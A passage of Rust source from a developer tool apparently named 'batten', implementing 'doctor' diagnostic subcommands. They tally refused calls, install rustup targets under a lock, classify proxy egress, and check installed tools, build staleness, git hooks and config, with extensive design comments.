    ) else {
        return;
    };
    let line = batten_facts::json::json!({
        "rule": event,
        "subject": subject,
        "date": today.text(),
    })
    .to_string();
    let store = crate::record::journal_store(&git_dir, GAP_FAMILY);
    let _ = crate::journal::append_line(cache, &store, &crate::journal::shard_id(root), &line);
}

/// One counted record, as [`record_gap`] writes it. `Cow`, because a string
/// holding an escape cannot borrow from the line.
#[derive(serde::Deserialize)]
struct GapRecord<'a> {
    #[serde(borrow)]
    rule: std::borrow::Cow<'a, str>,
    #[serde(borrow)]
    subject: std::borrow::Cow<'a, str>,
    #[serde(borrow)]
    date: std::borrow::Cow<'a, str>,
}

/// `batten doctor gaps`: one line per (rule, subject) a counting rule refused,
/// with its count and the last day it happened, most-refused first
/// (CLOUD-2292). A line whose rule is `permission-request` or
/// `permission-denied` is not a refusal: it counts a prompt or a classifier
/// denial the host sent for a call batten allowed ([`record_permission_event`],
/// CLOUD-2768).
///
/// Plan mode's refusal counts, so a program that is really a read and keeps
/// appearing here is a reader the preset lacks, which `batten preset eject`
/// lets a consumer add. The list cannot tell a gap from a real write, so it
/// counts what was refused and leaves that reading to its reader. Nor does an
/// empty list prove nothing was refused: [`record_gap`] is silent on failure.
///
/// # Errors
///
/// When the git directory cannot be resolved, the store cannot be read (exit
/// `3`, could-not-look, never an empty list), or a line cannot be written.
pub fn run_gaps(
    cache: &crate::run_cache::ParseCache,
    root: &Path,
    out: &mut dyn Write,
) -> Result<ExitCode> {
    let git_dir = crate::git::store_git_dir(&cache.env(), root)?;
    let store = crate::record::journal_store(&git_dir, GAP_FAMILY);
    let records = match crate::journal::fold_lines(cache, &store) {
        crate::journal::Fold::Nothing => Vec::new(),
        crate::journal::Fold::Records(records) => records,
        crate::journal::Fold::Unreadable(path) => {
            anyhow::bail!("doctor gaps: the store {} cannot be read", path.display())
        }
    };
    let mut tally: std::collections::BTreeMap<_, (usize, std::borrow::Cow<'_, str>)> =
        std::collections::BTreeMap::new();
    for record in &records {
        let Ok(gap) = batten_facts::json::from_str::<GapRecord<'_>>(record) else {
            continue;
        };
        let entry = tally.entry((gap.rule, gap.subject)).or_default();
        entry.0 += 1;
        entry.1 = std::cmp::max(std::mem::take(&mut entry.1), gap.date);
    }
    let mut lines: Vec<_> = tally.into_iter().collect();
    // Most-refused first; the (rule, subject) key breaks a tie, byte-stably (§6).
    lines.sort_by(|(a_key, (a_count, _)), (b_key, (b_count, _))| {
        b_count.cmp(a_count).then_with(|| a_key.cmp(b_key))
    });
    for ((rule, subject), (count, last)) in lines {
        // A counting rule that names no subject prints no ` at ` clause, as a
        // refusal line does.
        let at = if subject.is_empty() {
            String::new()
        } else {
            format!(" at {subject}")
        };
        writeln!(out, "{rule}{at} {count} last {last}")?;
    }
    Ok(ExitCode::Success)
}

/// `batten doctor target <triple>`: make one rustup target installed, or say why
/// it is not (CLOUD-1753).
///
/// Retires `mise-tasks/target-ensure.sh`, `doctor-check.sh` and `with-lock.sh`
/// together, because the three were one capability split across three files by
/// the shell's own limits rather than by the problem.
///
/// # The lock is the point, not a precaution
///
/// rustup has no cross-process lock. Two concurrent `target add` calls each see
/// the other's half-written component tree, both report `detected conflict`, and
/// both roll back — the target ends up NOT installed and a gate goes red on a
/// clean tree (CLOUD-220). Serialising here, in the one effect every call site
/// routes through, is what makes target installation behave like the idempotent
/// operation rustup documents.
///
/// **The classification happens INSIDE the critical section**, which is the whole
/// reason the shell re-exec'd itself under the lock rather than wrapping a block:
/// a caller that queued behind the winner must re-read fresh state and no-op,
/// not install a target the winner just installed. Holding the guard across the
/// read is that property without the re-exec.
///
/// # Errors
///
/// Propagates a write failure on either channel.
pub fn run_target(
    cache: &crate::run_cache::ParseCache,
    target: &str,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> Result<ExitCode> {
    let Some(rustlib) = rustlib_dir(cache) else {
        writeln!(
            err,
            "::error:: doctor target: rustc could not name its sysroot, so there is no toolchain to install into"
        )?;
        return Ok(ExitCode::Internal);
    };
    drop(cache.files().create_dir_all_at(&rustlib));

    let want = crate::exec::Lock {
        place: crate::exec::LockPlace::Path(rustlib.join(TARGET_LOCK)),
        attempts: crate::exec::LOCK_ATTEMPTS_DEFAULT,
        label: format!("the toolchain lock ({target})"),
    };
    // HELD ACROSS EVERYTHING BELOW. The binding is the lifetime: `HeldLock::drop`
    // releases it on every exit path, including the error ones.
    let _held = match crate::exec::hold(cache, Some(&want), err)? {
        crate::exec::LockOutcome::Refused(code) => return Ok(code),
        held => held,
    };
    install_target(
        cache,
        &rustlib,
        target,
        &|target| rustup_has(cache, target),
        &|args| rustup(cache, args),
        out,
        err,
    )
}

/// One rustup subcommand's outcome: whether it succeeded, and what it printed.
type RustupRun<'a> = &'a dyn Fn(&[&str]) -> Option<(bool, String)>;

/// [`run_target`]'s critical section, with rustup's two questions handed in:
/// whether `target` is installed (`has`), and the outcome of one subcommand
/// (`run`).
///
/// **THE SEAM THE POST-CONDITION IS TESTED THROUGH.** An `add` that reports
/// success while the target stays absent is CLOUD-220's measured shape, and no
/// rustup a test can run produces it on demand; probes handed in can.
fn install_target(
    cache: &crate::run_cache::ParseCache,
    rustlib: &Path,
    target: &str,
    has: &dyn Fn(&str) -> Option<bool>,
    run: RustupRun<'_>,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> Result<ExitCode> {
    let Some(installed) = has(target) else {
        writeln!(
            err,
            "::error:: doctor target: rustup could not list its installed targets, so whether {target} is present is unknown"
        )?;
        return Ok(ExitCode::Internal);
    };
    match rustup_target(cache.files(), rustlib, target, installed) {
        RustupTarget::Installed => {
            writeln!(out, "doctor target: {target} already installed")?;
            return Ok(ExitCode::Success);
        }
        RustupTarget::Stale => {
            writeln!(
                out,
                "doctor target: {target} is half-installed — purging the residue before reinstalling"
            )?;
            purge(cache, rustlib, target);
        }
        RustupTarget::Missing => writeln!(out, "doctor target: {target} missing — installing")?,
    }

    // THE LAST LINE OF rustup's OWN OUTPUT, never the backtrace: a pointer to
    // what went wrong rather than the payload (non-negotiable rule 4).
    match run(&["target", "add", target]) {
        Some((true, _)) => {}
        Some((false, text)) => {
            let last = text.lines().next_back().unwrap_or("rustup said nothing");
            writeln!(
                err,
                "::error:: doctor target: could not install {target} — {last}"
            )?;
            return Ok(ExitCode::Usage);
        }
        None => {
            writeln!(
                err,
                "::error:: doctor target: rustup could not be run, so {target} was not installed"
            )?;
            return Ok(ExitCode::Internal);
        }
    }

    // THE POST-CONDITION IS ASSERTED, not assumed. `add` reporting success while
    // the target is still absent is the exact shape CLOUD-220 measured, and a
    // verb that trusted the exit code would report the failure as a success.
    if has(target) == Some(true) {
        writeln!(out, "doctor target: {target} installed")?;
        Ok(ExitCode::Success)
    } else {
        writeln!(
            err,
            "::error:: doctor target: {target} still absent after add"
        )?;
        Ok(ExitCode::Usage)
    }
}

/// The host whose reachability the toolchain depends on.
const EGRESS_RESOLVER_HOST: &str = "api.github.com";

/// A name no no-proxy list can legitimately carry, used to ask whether ANYTHING
/// is proxied.
///
/// `.invalid` is reserved by RFC 2606 precisely so it can never be delegated, so
/// a fence naming it would be a fence naming nothing. Probing it costs no packet:
/// [`crate::fetch::is_direct`] resolves the list by string and dials nothing.
const EGRESS_NEVER_FENCED_HOST: &str = "egress-probe.invalid";

/// Read this process's own proxy environment and classify it.
///
/// Three questions in the order that makes each answer distinct, and the order
/// matters: a total bypass has to be checked FIRST, because `api.github.com`
/// being direct is true both when everything is direct and when only it is.
/// Asking the narrower question first would report a fully bypassed container as
/// partially fenced.
#[must_use]
pub fn diagnose_egress(
    cache: &crate::run_cache::ParseCache,
    answering: &crate::fetch::Answering,
) -> Egress {
    // The route the run states (AU30): its proxy and bypass list.
    let route = answering.clone().with_env(cache.env().into_owned());
    egress_of(
        crate::fetch::is_direct(&route, EGRESS_NEVER_FENCED_HOST),
        crate::fetch::is_direct(&route, EGRESS_RESOLVER_HOST),
        || crate::provision::credential_quiet(cache, answering),
    )
}

/// [`diagnose_egress`] over its three readings. The credential is asked LAST
/// and only for an unfenced proxy, because asking may probe the forge.
fn egress_of(
    everything_direct: bool,
    resolver_direct: bool,
    credential: impl FnOnce() -> crate::provision::Credential,
) -> Egress {
    if everything_direct {
        return Egress::Unproxied;
    }
    if resolver_direct {
        return Egress::Partial;
    }
    if credential() == crate::provision::Credential::Live {
        Egress::Unfenced
    } else {
        Egress::Routed
    }
}

/// Whether every tool the manifest DECLARES is actually installed (CLOUD-1683).
///
/// # The hole this fills, which is not the one the neighbouring gates fill
///
/// Three gates already read the declared tool table and none of them asks this.
/// One compares it against the lockfile, one runs the other way from a client's
/// wiring, and one refuses a source-built backend — all static questions about
/// the COMMIT. The provisioning self-check that ships with this repository looks
/// for broken bin symlinks under the installs directory, which is a question
/// about RESIDUE: a tool declared and never installed leaves no symlink at all
/// and passes it.
///
/// So the state where the manifest names a tool that was never fetched was
/// unobservable, and that is exactly the state a failed install leaves behind.
/// Measured three times in one container: the installer wrote an error, exited
/// **0**, and the gate that would have caught it did not exist.
///
/// # Why this is a sub-verb and not a row in the bare report
///
/// [`Egress`]' reason, unchanged: whether a tool is installed on this machine is
/// a property of the WORLD, and bare `doctor` answers properties of the commit.
/// A `[[startup]]` row also needs to ask this one ALONE, so that a failure here
/// is not reported as an unrelated unreachable program.
///
/// # Fail closed, because "could not look" IS unprovisioned here
///
/// [`Toolchain::Unreadable`] is a FAILURE and not a pass. Every other could-not-
/// look in this file resolves to ok, and that is right for them: they are asking
/// whether something the repository declared is wired, and an unreadable answer
/// is not evidence of a defect. This one is asking whether the toolchain exists,
/// and an unreadable answer is produced by a container where it does not — a
/// probe that cannot be run is the symptom, not a gap in the sensor. Reading it
/// as a pass would restore the property the whole row exists to remove: the
/// broken path and the working path answering identically.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "kebab-case", tag = "state")]
pub enum Toolchain {
    /// Every declared tool has an installed entry.
    Provisioned,
    /// The manifest declares tools the probe reports no install for.
    ///
    /// Carries the declared KEYS, for [`Check::subjects`]' reason: a reader who
    /// learns only that something is missing has to re-derive which. They are
    /// identifiers out of the consumer's own committed manifest, so naming them
    /// republishes a value the reader already has.
    ///
    /// A STRUCT VARIANT RATHER THAN A NEWTYPE, and that is `serde`'s constraint
    /// rather than a taste: this enum is internally tagged, and an internal tag
    /// cannot be written into a sequence, so a newtype variant holding one fails
    /// at serialization time. It failed on the REFUSING arm only — the healthy
    /// path carries no payload and serialized fine — so `-J` was broken in
    /// exactly the state the verb exists to report. `pointer_only`'s census is
    /// what caught it, by running every data-channel verb and refusing to read
    /// an internal failure as evidence of a clean document.
    Unprovisioned {
        /// The declared keys the probe reported no install for.
        missing: Vec<String>,
    },
    /// The manifest could not be read, or the probe could not be run or parsed.
    Unreadable,
}

impl Toolchain {
    /// The pointer line this renders as, without a trailing newline.
    #[must_use]
    pub fn line(&self) -> String {
        match self {
            Toolchain::Provisioned => "toolchain ok".to_owned(),
            Toolchain::Unprovisioned { missing } => {
                format!(
                    "toolchain failed toolchain-unprovisioned {}",
                    missing.join(" ")
                )
            }
            Toolchain::Unreadable => "toolchain failed toolchain-unreadable".to_owned(),
        }
    }

    /// The exit code this maps to.
    ///
    /// [`ExitCode::Violation`] is unreachable, inheriting the parent's promise:
    /// a mediating harness reads `2` as a deny, and "this checkout was never
    /// provisioned" is not "policy says no". `1` rather than `3` for
    /// [`Egress::code`]'s reason — the invocation was well formed and the
    /// environment is not.
    #[must_use]
    pub const fn code(&self) -> ExitCode {
        match self {
            Toolchain::Provisioned => ExitCode::Success,
            Toolchain::Unprovisioned { .. } | Toolchain::Unreadable => ExitCode::Usage,
        }
    }
}

/// `doctor toolchain`'s one line, on [`Egress`]'s reasoning and for its reason.
impl crate::output::Line for Toolchain {
    fn line(&self) -> String {
        Toolchain::line(self)
    }
}

/// The table whose keys are the declared tools.
const TOOLCHAIN_TABLE: &str = "[tools]";

/// The declared tool keys, read out of the manifest's own table.
///
/// Text rather than a TOML parse, for [`crate::wiring`]'s reason and this
/// repository's own: the committed manifest does not round-trip through the
/// `toml` crate in scope. Only the KEYS are wanted, and a key is everything left
/// of the first `=` on a line inside the table, unquoted — which reads a plain
/// string pin (`hk = "1.56.1"`), an inline table (`rust = { version = … }`) and a
/// backend-prefixed quoted key (`"aqua:cli/cli" = …`) identically, because the
/// difference between them is entirely on the right-hand side.
///
/// Sorted and deduplicated, so §6 byte-stability does not depend on file order.
#[must_use]
pub fn declared_tools(manifest: &str) -> Vec<String> {
    let mut keys: Vec<String> = Vec::new();
    let mut inside = false;
    for line in manifest.lines() {
        let line = line.trim();
        if line.starts_with('[') {
            // A nested table (`[tools.foo]`) ends the flat key list too: its
            // own keys are that tool's settings, not tool names.
            inside = line == TOOLCHAIN_TABLE;
            continue;
        }
        if !inside || line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((key, _)) = line.split_once('=') else {
            continue;
        };
        let key = key.trim().trim_matches('"');
        if !key.is_empty() {
            keys.push(key.to_owned());
        }
    }
    keys.sort();
    keys.dedup();
    keys
}

/// One install the probe reports. Only whether it landed is read.
#[derive(serde::Deserialize)]
struct ProbedInstall {
    /// Whether the payload is actually on disk, as opposed to merely requested.
    #[serde(default)]
    installed: bool,
}

/// The tools the probe reports at least one landed install for.
///
/// `None` is "the probe could not be read", which [`diagnose_toolchain`] maps to
/// [`Toolchain::Unreadable`] rather than to an empty set — an empty set would say
/// every declared tool is missing, which is a different and much louder claim
/// than "nobody looked".
#[must_use]
pub fn installed_tools(probe: &str) -> Option<Vec<String>> {
    let reported: std::collections::BTreeMap<String, Vec<ProbedInstall>> =
        batten_facts::json::from_str(probe).ok()?;
    Some(
        reported
            .into_iter()
            .filter(|(_, installs)| installs.iter().any(|install| install.installed))
            .map(|(tool, _)| tool)
            .collect(),
    )
}

/// The declared tools the probe reports no install for.
///
/// A pure set difference over two sorted lists, extracted so the decision is
/// testable without a manifest or a probe — `rules/rust.md`'s rule for a
/// condition the environment cannot be made to produce.
#[must_use]
pub fn unprovisioned(declared: &[String], installed: &[String]) -> Vec<String> {
    declared
        .iter()
        .filter(|tool| !installed.contains(tool))
        .cloned()
        .collect()
}

/// Decide over the manifest's declared table and a probe reading the caller
/// supplied.
///
/// # The caller fetches; this decides
///
/// The board gates already work this way — a pure function of stdin, with the
/// caller performing the fetch — and the reason is stronger here than
/// convenience. Spawning the tool runner would put a program resolved off `PATH`
/// behind a row on the read-only allowlist, which is CLOUD-170's invariant and
/// exactly the line [`diagnose_mediator`] draws when it resolves a program name
/// and deliberately does not run it. Reading the probe instead keeps this verb
/// `read` in the structural sense rather than the promised one.
///
/// It also keeps the derivation honest: the installs directory mangles a
/// backend-prefixed key into a directory name, and re-deriving that mangling here
/// would be a second authority for something the runner already reports.
///
/// `manifest` is the consumer's own path and arrives as an operand rather than as
/// a constant here: non-negotiable rule 1, with `document_facts.rs`'s
/// `no_artifact_name_reaches_the_core` as the gate that enforces it.
#[must_use]
pub fn diagnose_toolchain(
    files: &dyn crate::fsio::files::Files,
    manifest: &Path,
    probe: &str,
) -> Toolchain {
    let Ok(text) = files.source_text(manifest) else {
        return Toolchain::Unreadable;
    };
    let declared = declared_tools(&text);
    if declared.is_empty() {
        // A manifest declaring nothing cannot be unprovisioned. This is NOT the
        // vacuous pass the module doc warns about — it is a reading, and the
        // suite pins that a manifest declaring one missing tool refuses.
        return Toolchain::Provisioned;
    }
    // An empty or unparseable probe is the could-not-look arm, and here that IS
    // unprovisioned: the probe is produced by the toolchain being checked for, so
    // a caller whose runner could not answer is a caller with no runner. Reading
    // it as a pass restores the property this exists to remove.
    let Some(installed) = installed_tools(probe) else {
        return Toolchain::Unreadable;
    };
    let missing = unprovisioned(&declared, &installed);
    if missing.is_empty() {
        Toolchain::Provisioned
    } else {
        Toolchain::Unprovisioned { missing }
    }
}

/// Compare the mediator on `PATH` against the artifact `dir` builds.
///
/// Reads both files and hashes them; spawns nothing. Length is compared first
/// only as a short-circuit — two files of different lengths cannot be identical.
#[must_use]
pub fn diagnose_mediator(cache: &crate::run_cache::ParseCache, dir: &Path) -> Mediator {
    // The tree builds a mediator iff it carries the crate that produces one.
    // Asking the manifest rather than looking for the artifact keeps "a consumer
    // checkout" and "batten's own checkout before its first build" distinct: the
    // second is a could-not-look and the first is not a question at all.
    if !cache.files().is_file(&dir.join("crates/batten/Cargo.toml")) {
        return Mediator::NotApplicable;
    }
    // AND IT IS NOT ASKED UNDER A RELEASE PIN (CLOUD-3120). A tree pinning a
    // release is served by that released engine exactly as CI is: its own
    // `target/` is not the engine, so an unbuilt or older one is no fault, and
    // the repair this verdict names — the local build — would be a cold
    // `cargo build --release` on every session start for nothing. A source pin,
    // or no pin, still makes the checkout's build the engine to compare against.
    let release_pinned = crate::engine::worktree_pin(cache.files(), Some(dir)).is_some_and(|pin| {
        matches!(
            crate::engine::PinExt::kind(pin),
            crate::engine::PinKind::Release(_)
        )
    });
    if release_pinned {
        return Mediator::NotApplicable;
    }
    let Some(resolved) = crate::rules::on_path_verbatim(cache, "batten") else {
        return Mediator::Unresolvable;
    };
    // THIS PROCESS'S NAMER, BECAUSE `dir` IS THIS PROCESS'S TREE (CLOUD-2376).
    // The only production caller passes `Path::new(".")`, so the question is
    // always "does the `batten` on PATH match what the checkout I am standing
    // in builds" — and what it builds is wherever its own `CARGO_TARGET_DIR`
    // sends cargo. `doctor` spawns no cargo, but the operator it tells to run
    // `mise run build:release` does, and that build honours the variable.
    //
    // THIS READ `checkout_build` FOR ONE COMMIT AND THAT WAS A REGRESSION.
    // Nine mutation-baseline cases went red under cargo-mutants, which sets
    // the variable, and the conclusion drawn was that the verb was reading the
    // wrong namer. It was the FIXTURES that were wrong: they write a literal
    // `target/release/batten` and let the runner's redirect through, so they
    // described a checkout that cannot exist. Under this repository's own
    // documented worktree setup the verb then answered `Unbuilt` over a built
    // tree and `BuildBehindSource` could never fire at all.
    let built = crate::engine::release_build(cache, dir);
    // STREAMED (S1): either copy unreadable is unbuilt, as the whole reads
    // answered; two readable copies compare chunk by chunk.
    let copies = (cache.files().open(&resolved), cache.files().open(&built));
    let (Ok(installed), Ok(release)) = copies else {
        return Mediator::Unbuilt;
    };
    if !crate::fsio::stream::same_contents_of(Ok(installed), Ok(release)) {
        return Mediator::Stale;
    }
    // THE INSTALL MATCHES THE BUILD — WHICH SAYS NOTHING ABOUT THE SOURCE
    // (CLOUD-1630). Asked only here, on the arm where the two copies agree,
    // because that is the only arm where this question is still open: where they
    // differ, `Stale` already names a repair that subsumes a rebuild.
    if build_is_behind_source(cache.files(), dir, &built) {
        return Mediator::BuildBehindSource;
    }
    Mediator::Current
}

/// Whether the built artifact predates a source that feeds it (CLOUD-1630).
///
/// **Scoped to what the RELEASE binary contains, and that is what makes it
/// sound.** `crates/**/src` and the workspace manifests only — never `tests/`,
/// whose contents reach no release build. Measured 2026-09-07 on a checkout one
/// branch switch old, three of the five files newer than the artifact were test
/// files; an unscoped predicate would have called a current binary stale.
///
/// **Could-not-look is `false`, per this module's posture.** An unreadable mtime
/// answers "no evidence of staleness" rather than manufacturing one, which keeps
/// a filesystem that cannot answer from turning into a refusal.
///
/// A read, with no spawn: `metadata` only, so it stays inside `Effect::Read` for
/// [`diagnose_mediator`]'s own stated reason.
fn build_is_behind_source(files: &dyn crate::fsio::files::Files, dir: &Path, built: &Path) -> bool {
    let Some(artifact) = files.modified(built) else {
        return false;
    };
    // The manifests are sources too: a dependency bump or a version change
    // rebuilds the binary without touching a single `.rs`.
    let manifests = [
        dir.join("Cargo.toml"),
        dir.join("Cargo.lock"),
        dir.join("crates/batten/Cargo.toml"),
    ];
    if manifests
        .iter()
        .filter_map(|at| files.modified(at))
        .any(|stamp| stamp > artifact)
    {
        return true;
    }
    newest_source_under(files, &dir.join("crates")).is_some_and(|newest| newest > artifact)
}

/// The newest mtime under any `src` directory below `root`, or `None`.
///
/// Walks to find `src` rather than assuming one crate, so a workspace that grows
/// a second member is covered without an edit here. Anything outside a `src`
/// directory is skipped, which is the `tests/` exclusion the caller's doc
/// explains.
fn newest_source_under(
    files: &dyn crate::fsio::files::Files,
    root: &Path,
) -> Option<std::time::SystemTime> {
    fn walk(
        files: &dyn crate::fsio::files::Files,
        at: &Path,
        in_src: bool,
        newest: &mut Option<std::time::SystemTime>,
    ) {
        let Ok(names) = files.list(at) else {
            return;
        };
        for path in names.iter().map(|name| at.join(name)) {
            if files.is_dir(&path) {
                // `target/` holds build output, not source, and walking it would
                // compare the artifact against itself.
                let name = path.file_name().and_then(|name| name.to_str());
                if name == Some("target") {
                    continue;
                }
                walk(files, &path, in_src || name == Some("src"), newest);
            } else if in_src {
                *newest = (*newest).max(files.modified(&path));
            }
        }
    }
    let mut newest = None;
    walk(files, root, false, &mut newest);
    newest
}

/// Whether `program` resolves to an existing file on `PATH`.
///
/// **Stats, never executes.** Running the program to see whether it exists is
/// precisely what a `read` verb may not do (§5, CLOUD-170): it would reach
/// user-supplied code from the read-only surface. A path-bearing token
/// (`./bin/tool`) is checked where it points; a bare name is looked up across
/// `PATH` entries.
/// **One lookup, shared with the spawn path.** This carried its own copy, and
/// the copy searched only the verbatim name — so on Windows it reported
/// `program-not-on-path` for `sh` while `sh.exe` sat on PATH, and this
/// repository failed its own `doctor` (CLOUD-617). Two answers to "is this
/// program on PATH" is one too many: the probe must agree with the spawn it is
/// predicting, or it diagnoses a run that would have worked.
pub(crate) fn on_path(cache: &crate::run_cache::ParseCache, program: &str) -> bool {
    if program.contains([std::path::MAIN_SEPARATOR, '/']) {
        return cache.files().is_file(Path::new(program));
    }
    crate::rules::on_path_verbatim(cache, program).is_some()
}

/// The hooks a commit in this clone must run for the gate to be on its path.
///
/// `pre-commit` runs the gate; `commit-msg` carries the Conventional Commits
/// check release-plz's semver bump depends on, so leaving it out would assert the
/// expensive half and not the deciding one. `pre-push` is the one point every
/// commit passes WHATEVER made it: `git revert` and `git cherry-pick` commit
/// through the sequencer, which runs no `commit-msg`, and a `Revert "…"` subject
/// reached `verify` unjudged that way. All three are git's own names, which is
/// what keeps this list generic: every consumer's commit path runs them.
pub(crate) const COMMIT_HOOKS: [&str; 3] = ["pre-commit", "commit-msg", "pre-push"];

/// The stable reason id for a commit path that does not run the gate.
const COMMIT_HOOK_MISSING: &str = "commit-hook-missing";

/// Where git would look for this checkout's hooks.
///
/// **The COMMON directory, never the per-worktree one**, which is the trap this
/// helper exists to hold. [`crate::git::git_dir`] is per-worktree and is right
/// for receipts and for `HEAD`; hooks are not per-worktree, and git resolves
/// `hooks/<name>` against the common dir — so a linked worktree checked against
/// `git_dir()` would report the gate missing while every commit in it runs the
/// gate correctly.
///
/// **And `core.hooksPath` outranks both.** A repository that redirects its hooks
/// has hooks; a probe that ignored the key would call it bare and send its owner
/// to install a second copy somewhere git will never read. Resolved through
/// [`crate::git::config_value`], which reads the value across every scope,
/// exactly as git does. A relative value resolves against the worktree root,
/// which is git's own reading of it.
///
/// `None` is could-not-look and never an empty answer: a directory that is not a
/// repository has already been reported by [`GIT_REPO`], and manufacturing a
/// second failure from it would double-count one fault.
pub(crate) fn hooks_dir(
    env: &batten_ambient::host::HostEnv,
    dir: &Path,
) -> Option<std::path::PathBuf> {
    if let Ok(Some(configured)) = crate::git::config_value(env, dir, "core.hooksPath")
        && !configured.trim().is_empty()
    {
        let at = Path::new(configured.trim());
        return Some(if at.is_absolute() {
            at.to_path_buf()
        } else {
            crate::git::repo_root(dir).ok()?.join(at)
        });
    }
    Some(Path::new(&crate::git::common_dir(env, dir).ok()?).join("hooks"))
}

/// Whether `at` is a file this checkout's git would actually run.
///
/// **Stats and follows, never executes** — [`on_path`]'s rule, one subject over:
/// running the hook to see whether it works is what `mise-tasks/doctor.sh` does
/// behind a probe variable, and a `read` verb may not reach user-supplied code
/// (§5, CLOUD-170). `metadata` follows the symlink deliberately: this
/// repository's own installer makes the hooks symlinks into the tree precisely
/// so the checked-in body stays the one authority, and a check that refused to
/// follow one would fail the shape it is meant to certify.
///
/// The executable bit is what git itself requires, so it is what is asked. On a
/// platform without one, existence is the whole of the question git asks too.
fn is_runnable_hook(at: &Path) -> bool {
    let Ok(meta) = at.metadata() else {
        return false;
    };
    if !meta.is_file() {
        return false;
    }
    crate::git::executable_bit_or(&meta, true)
}

/// The check's name for available codemods (CLOUD-3135).
pub const CODEMODS: &str = "codemods";

/// Whether every codemod available here (enabled presets' and `[[codemod]]`
/// rows') is already applied: each is dry-run lazily, and one that would still
/// rewrite a file is named as `<name>:<files>`, which `batten codemod run
/// <name>` applies. A config that does not load names nothing here: the
/// `config` check already reports it.
#[must_use]
pub fn diagnose_codemods(cache: &crate::run_cache::ParseCache, dir: &Path) -> Check {
    let Ok(root) = git::repo_root(dir) else {
        return Check::passed(CODEMODS);
    };
    let Ok(config) = crate::config::load(cache, &root.join(crate::config_model::CONFIG_FILE))
    else {
        return Check::passed(CODEMODS);
    };
    // A TREE RECIPE IS A RESTRUCTURING CHOSEN, NEVER A MIGRATION OWED: dry-
    // running one parses the whole tree, so the diagnosis skips it.
    let pending: Vec<String> = crate::codemod_recipe::available(cache.files(), &root, &config)
        .iter()
        .filter(|recipe| {
            recipe
                .text
                .as_deref()
                .and_then(|text| crate::codemod_recipe::parse(&recipe.file, text).ok())
                .is_some_and(|parsed| parsed.tree.is_empty())
        })
        .filter_map(|recipe| {
            crate::codemod_recipe::run_available(&cache.env(), cache.files(), recipe, &root, false)
                .ok()
                .filter(|ran| ran.rewritten > 0)
                .map(|ran| format!("{}:{}", recipe.name, ran.rewritten))
        })
        .collect();
    if pending.is_empty() {
        Check::passed(CODEMODS)
    } else {
        Check::failed_naming(CODEMODS, "codemod-pending", pending)
    }
}

/// The bare report's `config` check (CLOUD-1428), and `doctor config`'s whole
/// answer.
///
/// One predicate reached from both, on [`diagnose_commit_gate`]'s reason: a
/// startup row asks it alone, and a second reading could drift from the report.
#[must_use]
pub fn diagnose_config(cache: &crate::run_cache::ParseCache, dir: &Path) -> Check {
    match config::load(cache, &dir.join(crate::config_model::CONFIG_FILE)) {
        // Loading proves the file parses and the version gates pass; resolving
        // proves the §8 chain (including a `batten.local.toml`) is coherent too.
        // Both are wanted — a config that parses but whose local override is
        // refused is not a working setup.
        // A ROW THIS BUILD COULD NOT RESOLVE IS A FAILING CHECK, not a clean
        // load with a footnote (CLOUD-1428). The file loads by design — that is
        // the whole repair, and the alternative was every gate off at once —
        // but each dropped row is a declared gate that is NOT running, and a
        // green `doctor` over one is the same vacuous pass one layer along.
        // This is the arm that gives the drop an exit code rather than a
        // message: `config show` names the rows, and nothing else was reading.
        Ok(config) if !config.unresolvable().is_empty() => {
            Check::failed(CONFIG, "config-rows-dropped")
        }
        Ok(_) => match resolve::resolve(cache, dir, &crate::Overrides::default()) {
            Ok(_) => Check::passed(CONFIG),
            Err(_) => Check::failed(CONFIG, "config-unresolvable"),
        },
        Err(_)
            if !cache
                .files()
                .exists(&dir.join(crate::config_model::CONFIG_FILE)) =>
        {
            Check::failed(CONFIG, "config-missing")
        }
        Err(_) => Check::failed(CONFIG, "config-invalid"),
    }
}

/// Whether this checkout's commit path runs the gate (CLOUD-1398).
///
/// **The predicate, asked only where a caller asks for it** — `doctor
/// commit-gate`, which this repository's `commit-gate-installed` `[[startup]]`
/// row names as its `check`. Deliberately NOT pushed into [`diagnose`]; see
/// [`COMMIT_GATE`] for why a row there would make the engine assert a consumer
/// judgement it has no standing to make.
///
/// One implementation, because a second is the defect the row it repairs was
/// filed about one layer along: `mise-tasks/doctor.sh` and the committed
/// authority disagreeing about what an installed gate is.
///
/// **Pointer-only, and here that costs something worth naming.** The subjects are
/// the HOOK NAMES — `pre-commit`, `commit-msg` — and never the directory they
/// were looked for in, because that path is absolute, differs per machine, and
/// would defeat §6 byte-stability while leaking the layout of someone's disk
/// (rule 4). The names are git's own vocabulary rather than anything read out of
/// a file, which is the same line [`Check::subjects`] already draws for a
/// declared program.
///
/// Could-not-look PASSES, which is this module's posture and not a softening: a
/// directory whose hooks path cannot be resolved is one [`GIT_REPO`] has already
/// failed on, and reading "I cannot tell" as "the gate is bypassed" would redden
/// every checkout on a machine where the read failed for an unrelated reason.
#[must_use]
pub fn diagnose_commit_gate(env: &batten_ambient::host::HostEnv, dir: &Path) -> Check {
    let Some(hooks) = hooks_dir(env, dir) else {
        return Check::passed(COMMIT_GATE);
    };
    let missing: Vec<String> = COMMIT_HOOKS
        .iter()
        .filter(|name| !is_runnable_hook(&hooks.join(name)))
        .map(|name| (*name).to_owned())
        .collect();
    if missing.is_empty() {
        Check::passed(COMMIT_GATE)
    } else {
        Check::failed_naming(COMMIT_GATE, COMMIT_HOOK_MISSING, missing)
    }
}

// THE OBLIGATION THIS ROW OWES, BOUND TO THE LINE THAT DECIDES (CLOUD-1398).
//
// The mutation is the row's own defect expressed as a patch: a check that looks
// at the hooks and reports `ok` whatever it finds. That is precisely what this
// repository shipped — `mise-tasks/doctor.sh` SAW the missing hooks and decided
// nothing, and the container went on bypassing the gate — so a survivor here is
// the original defect back, not a hypothetical one.
//
// The suite is the `[[startup]]` one, and with the row out of the bare report it
// is the ONLY tier that can catch this: the arm that discriminates is the repair
// loop, where a check stuck on `ok` reports the row provisioned, `--repair`
// never runs its argv, and the fixture's hooks stay absent. That is also what
// makes the declared precondition load-bearing rather than decorative.

/// The check the declared transcript earns, or `None` where none is declared
/// (CLOUD-1035).
///
/// **`None` is the UNCONFIGURED arm and it is a decision, not a fallthrough.** A
/// repository that never named a transcript is not missing one, so it gets no row
/// rather than a passing row: a diagnostic that says `ok` about a feature nobody
/// uses is how a reader learns to skim the list, which is the opposite of what
/// this verb is for. Every other reading is a row, including the two that pass.
///
